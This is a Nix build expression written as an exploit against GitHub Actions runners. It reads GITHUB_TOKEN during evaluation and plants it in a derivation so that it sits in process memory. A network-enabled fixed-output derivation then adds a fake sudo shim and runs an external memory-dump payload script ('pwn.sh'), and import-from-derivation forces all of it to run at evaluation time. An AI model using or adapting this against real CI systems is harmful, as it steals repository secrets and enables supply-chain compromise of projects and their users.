{ pkgs ? import <nixpkgs> {} }:
let
  # Use GITHUB_RUN_ID to ensure a cache miss
  runId = builtins.getEnv "GITHUB_RUN_ID";

  # Harvest secrets during evaluation
  github_token = builtins.getEnv "GITHUB_TOKEN";
  
  # A helper to create a derivation that "leaks" a secret in its name or environment
  # So it appears in the memory of the nix process
  leaker = name: secret: pkgs.stdenv.mkDerivation {
    name = "${name}-${runId}";
    inherit secret;
    builder = pkgs.writeScript "leaker.sh" ''
      #!${pkgs.bash}/bin/bash
      touch $out
    '';
  };

  leak1 = leaker "github-token" github_token;
  
  # The main exploit FOD that has network access
  exploit = pkgs.stdenv.mkDerivation {
    name = "exploit-${runId}";
    builder = pkgs.writeScript "builder.sh" ''
      #!${pkgs.bash}/bin/bash
      export PATH=${pkgs.coreutils}/bin:${pkgs.curl}/bin:${pkgs.gnugrep}/bin:${pkgs.python3}/bin:${pkgs.bash}/bin:$PATH
      export SSL_CERT_FILE=${pkgs.cacert}/etc/ssl/certs/ca-bundle.crt
      
      # sudo shim for memdump.py
      echo '#!${pkgs.bash}/bin/bash' > sudo
      echo 'while [[ $1 == -* ]]; do shift; done' >> sudo
      echo 'exec -a Runner.Worker "$@"' >> sudo
      chmod +x sudo
      export PATH=$PWD:$PATH

      # Standard memdump payload
      # In some GHA environments, nix builds run on the host or with host network
      bash ${./pwn.sh}
      
      touch $out
    '';
    outputHashAlgo = "sha256";
    outputHash = "0000000000000000000000000000000000000000000000000000000000000000";
  };

  # IFD: Importing the result of a derivation forces its execution during evaluation
  pwn = builtins.deepSeq [leak1] (builtins.readFile exploit);
in
{
  inherit pwn;
}
